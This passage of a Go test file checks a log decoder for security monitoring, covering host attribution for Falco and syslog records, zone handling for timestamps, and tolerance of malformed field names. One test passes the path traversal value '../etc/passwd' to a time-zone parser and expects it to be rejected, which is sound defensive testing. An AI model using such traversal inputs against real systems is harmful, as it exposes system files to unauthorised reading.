	for name, data := range map[string]string{"syslog": "<13>1 2026-12-27T08:15:01Z web-1 app 1 - - " + falco, "container": string(docker)} {
		e, err := (&Set{}).Decode(Input{Data: data, Host: "web-1", Received: now})
		if err != nil || e.Dataset != "falco.alert" || e.Host != "web-1" || e.Get("event.claimed_host") != "db-1" {
			t.Errorf("%s: %v, %s says %s, claimed %q", name, err, e.Dataset, e.Host, e.Get("event.claimed_host"))
		}
	}
}

func TestTimeWithoutZone(t *testing.T) {
	received := time.Date(2026, 12, 27, 8, 15, 3, 0, time.UTC)
	jakarta, err := Zone("Asia/Jakarta")
	if err != nil {
		t.Fatal(err)
	}
	plus, err := Zone("+07:00")
	if err != nil {
		t.Fatal(err)
	}
	line := func(at string) string {
		return at + " web-1 sshd[811]: Failed password for alice from 203.0.113.9 port 50122 ssh2"
	}
	want := time.Date(2026, 12, 27, 8, 15, 1, 0, time.UTC)
	for name, in := range map[string]Input{
		"utc":                 {Data: line("Dec 27 08:15:01")},
		"name":                {Data: line("Dec 27 15:15:01"), Zone: jakarta},
		"offset":              {Data: line("Dec 27 15:15:01"), Zone: plus},
		"sent now, Jakarta":   {Data: line("Dec 27 15:15:01"), Live: true},
		"sent now, New York":  {Data: line("Dec 27 03:15:01"), Live: true},
		"sent now, India":     {Data: line("Dec 27 13:45:01"), Live: true},
		"sent now, UTC":       {Data: line("Dec 27 08:15:01"), Live: true},
		"sent now, with zone": {Data: "<38>1 2026-12-27T15:15:01+07:00 web-1 sshd 811 - - Failed password for alice from 203.0.113.9 port 50122 ssh2", Live: true},
	} {
		in.Received = received
		if e, err := (&Set{}).Decode(in); err != nil || !e.Time.Equal(want) {
			t.Errorf("%s: %v, %s", name, err, e.Time)
		}
	}
	// Around New Year the year of the sender may not be the one in UTC.
	received = time.Date(2026, 12, 31, 20, 0, 3, 0, time.UTC)
	for name, in := range map[string]Input{"zone": {Zone: jakarta}, "sent now": {Live: true}} {
		in.Received, in.Data = received, line("Jan  1 03:00:01")
		if e, err := (&Set{}).Decode(in); err != nil || !e.Time.Equal(received.Add(-2*time.Second)) {
			t.Errorf("New Year, %s: %v, %s", name, err, e.Time)
		}
	}
	for _, bad := range []string{"Local", "+25:00", "+07:99", "../etc/passwd", "Mars/Phobos"} {
		if z, err := Zone(bad); err == nil {
			t.Errorf("%s became %v", bad, z)
		}
	}
}

// Names that are not allowed, and values nested without end, are left out of the
// fields. The record itself is not refused, or it would never reach a rule.
func TestNamesCannotHideARecord(t *testing.T) {
	long := strings.Repeat("k", event.MaxName+1)
	deep := strings.Repeat(`{"a":`, 200) + `1` + strings.Repeat(`}`, 200)
	e, err := (&Set{}).Decode(Input{Data: `{"action":"x","` + long + `":"1","":"2","deep":` + deep + `}`, Received: now})
	if err != nil {
		t.Fatal(err)
	}
	if err := e.Finish(now); err != nil || e.Action != "x" {
		t.Errorf("%v %+v", err, e)
	}
}
